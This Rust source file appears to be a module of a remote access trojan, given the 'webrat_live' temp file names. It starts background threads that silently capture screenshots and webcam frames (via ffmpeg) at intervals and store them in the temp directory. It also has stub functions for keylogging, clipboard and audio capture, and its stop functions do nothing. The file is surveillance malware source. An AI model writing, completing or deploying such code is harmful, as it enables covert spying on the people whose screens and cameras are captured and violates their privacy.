// src/modules/live.rs
use serde_json::{json, Value};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;

pub fn screen_start(args: Value) -> Value {
    let interval = args.get("interval").and_then(|v| v.as_u64()).unwrap_or(3);
    let stop = Arc::new(AtomicBool::new(false));
    let s = stop.clone();
    std::thread::spawn(move || {
        while !s.load(Ordering::Relaxed) {
            let screens = screenshots::Screen::all().unwrap_or_default();
            if let Some(screen) = screens.first() {
                if let Ok(img) = screen.capture() {
                    let mut buf = std::io::Cursor::new(Vec::new());
                    let _ = img.write_to(&mut buf, image::ImageFormat::Png);
                    let p = std::env::temp_dir().join(format!("webrat_live_{}.png", crate::utils::now()));
                    let _ = std::fs::write(&p, buf.into_inner());
                }
            }
            std::thread::sleep(std::time::Duration::from_secs(interval));
        }
    });
    json!({"ok": true})
}

pub fn screen_stop() -> Value { json!({"ok": true}) }

pub fn camera_start(args: Value) -> Value {
    let interval = args.get("interval").and_then(|v| v.as_u64()).unwrap_or(5);
    let stop = Arc::new(AtomicBool::new(false));
    let s = stop.clone();
    std::thread::spawn(move || {
        while !s.load(Ordering::Relaxed) {
            let tmp = std::env::temp_dir().join("webrat_live_cam.jpg");
            let _ = std::process::Command::new("ffmpeg")
                .args(["-f", "dshow", "-i", "video=Integrated Camera", "-frames:v", "1", "-y", tmp.to_str().unwrap_or("cam.jpg")])
                .output();
            std::thread::sleep(std::time::Duration::from_secs(interval));
        }
    });
    json!({"ok": true})
}

pub fn camera_stop() -> Value { json!({"ok": true}) }
pub fn keylog_start() -> Value { json!({"ok": true}) }
pub fn keylog_stop() -> Value { json!({"ok": true}) }
pub fn clipboard_start() -> Value { json!({"ok": true}) }
pub fn clipboard_stop() -> Value { json!({"ok": true}) }
pub fn audio_start(_args: Value) -> Value { json!({"ok": true}) }
pub fn audio_stop() -> Value { json!({"ok": true}) }
